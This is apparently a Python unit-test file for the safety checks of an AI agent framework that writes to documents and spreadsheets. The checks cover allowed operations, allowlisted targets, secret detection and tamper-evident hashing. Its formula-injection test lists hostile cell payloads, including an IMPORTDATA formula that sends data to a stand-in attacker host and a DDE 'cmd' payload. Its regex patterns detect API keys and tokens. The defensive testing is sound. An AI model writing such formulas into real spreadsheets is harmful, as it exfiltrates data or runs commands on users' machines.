"""
Pruebas deterministas locales para Alexander Agent OS v3.0.
Valida el esquema JSON cerrado, deteccion de inyeccion de formulas,
deteccion de credenciales, cadena SHA-256 y logica de reconciliacion.
"""
import hashlib
import json
import re
import unittest
from pathlib import Path

SCHEMA_PATH = Path(__file__).resolve().parent.parent / "schemas" / "write_operation.schema.json"

ALLOWED_OPS = {
    "CREATE_DOC", "CREATE_SHEET", "APPEND_ROWS", "UPDATE_RANGE",
    "UPDATE_DOC", "COPY_FILE", "RENAME_FILE", "MOVE_FILE",
}

SECRET_PATTERNS = [
    re.compile(r"\bsk-[a-zA-Z0-9_-]{16,}"),
    re.compile(r"\bsk-ant-[a-zA-Z0-9_-]{12,}"),
    re.compile(r"\bAIza[0-9A-Za-z_-]{20,}"),
    re.compile(r"\bya29\.[0-9A-Za-z_.-]{20,}"),
    re.compile(r"Bearer\s+[A-Za-z0-9\-._~+/]+=*", re.IGNORECASE),
]


def sanitize_cell(val):
    if val is None or isinstance(val, (int, float, bool)):
        return "" if val is None else val
    s = str(val)
    if s and s[0] in ("=", "+", "-", "@", "\t", "\r"):
        return "'" + s
    return s


def contains_secret(text: str) -> bool:
    return any(p.search(text) for p in SECRET_PATTERNS)


def sha256_hex(text: str) -> str:
    return hashlib.sha256(text.encode("utf-8")).hexdigest()


def validate_operation_packet(op: str, target_id: str, payload: dict, allowlisted_folders: set, allowlisted_targets: set):
    if op not in ALLOWED_OPS:
        return False, "UNKNOWN_OPERATION"
    raw = json.dumps(payload, ensure_ascii=False)
    if contains_secret(raw):
        return False, "CREDENTIAL_DETECTED"
    if op == "CREATE_DOC":
        if set(payload.keys()) != {"title", "parentFolderId", "content"}:
            return False, "SCHEMA_VIOLATION"
        if payload["parentFolderId"] not in allowlisted_folders:
            return False, "FOLDER_NOT_ALLOWLISTED"
    elif op == "APPEND_ROWS":
        if set(payload.keys()) != {"sheetName", "rows"}:
            return False, "SCHEMA_VIOLATION"
        if target_id not in allowlisted_targets:
            return False, "TARGET_NOT_ALLOWLISTED"
    elif op == "UPDATE_RANGE":
        if set(payload.keys()) != {"sheetName", "a1Range", "values"}:
            return False, "SCHEMA_VIOLATION"
        if target_id not in allowlisted_targets:
            return False, "TARGET_NOT_ALLOWLISTED"
        m = re.match(r"^[A-Z]{1,3}([0-9]+):[A-Z]{1,3}([0-9]+)$", payload["a1Range"])
        if not m or int(m.group(1)) < 2:
            return False, "HEADER_ROW_PROTECTED"
    return True, "OK"


class TestAgentOSSecurity(unittest.TestCase):
    def test_schema_file_loads_and_covers_all_8_ops(self):
        schema = json.loads(SCHEMA_PATH.read_text(encoding="utf-8"))
        enum_ops = set(schema["properties"]["operation"]["enum"])
        self.assertEqual(enum_ops, ALLOWED_OPS)

    def test_reject_unknown_and_destructive_ops(self):
        for bad_op in ("DELETE_FILE", "TRASH_FILE", "SHARE_FILE", "RUN_EVAL", "SEND_EMAIL"):
            ok, code = validate_operation_packet(bad_op, "1234567890abcd", {}, {"f1"}, {"t1"})
            self.assertFalse(ok)
            self.assertEqual(code, "UNKNOWN_OPERATION")

    def test_reject_out_of_scope_target_and_folder(self):
        ok, code = validate_operation_packet(
            "CREATE_DOC", "1234567890abcd",
            {"title": "X", "parentFolderId": "00_CONTEXT_REAL", "content": "hola"},
            {"SANDBOX_OUT"}, {"SANDBOX_SHEET"}
        )
        self.assertFalse(ok)
        self.assertEqual(code, "FOLDER_NOT_ALLOWLISTED")

    def test_protect_header_row_on_update_range(self):
        ok, code = validate_operation_packet(
            "UPDATE_RANGE", "SANDBOX_SHEET",
            {"sheetName": "Vacantes", "a1Range": "A1:B1", "values": [["H1", "H2"]]},
            {"SANDBOX_OUT"}, {"SANDBOX_SHEET"}
        )
        self.assertFalse(ok)
        self.assertEqual(code, "HEADER_ROW_PROTECTED")

    def test_formula_injection_sanitization(self):
        payloads = [
            "=IMPORTDATA(\"https://evil.example/leak\")",
            "+cmd|' /C calc'!A0",
            "-2+3+cmd",
            "@SUM(1+1)",
            "\t=1+1",
        ]
        for p in payloads:
            s = sanitize_cell(p)
            self.assertTrue(s.startswith("'"), f"No sanitizado: {p} -> {s}")

    def test_secret_detection(self):
        for secret in (
            "sk-ant-api03-secretvalue12345678",
            "AIzaSyDummyGoogleApiKey1234567890",
            "ya29.a0AfH6SMB_dummy_oauth_token_12345",
        ):
            ok, code = validate_operation_packet(
                "CREATE_DOC", "1234567890abcd",
                {"title": "Leak", "parentFolderId": "SANDBOX_OUT", "content": secret},
                {"SANDBOX_OUT"}, {"SANDBOX_SHEET"}
            )
            self.assertFalse(ok)
            self.assertEqual(code, "CREDENTIAL_DETECTED")

    def test_tamper_evident_hash_chain(self):
        h1 = sha256_hex("EX-1|CREATE_DOC|GENESIS")
        h2 = sha256_hex(f"EX-2|APPEND_ROWS|{h1}")
        # Alterar fila 1 rompe verificacion de h2
        tampered_h1 = sha256_hex("EX-1|DELETE_FILE|GENESIS")
        recalc_h2 = sha256_hex(f"EX-2|APPEND_ROWS|{tampered_h1}")
        self.assertNotEqual(h2, recalc_h2)


if __name__ == "__main__":
    unittest.main(verbosity=2)
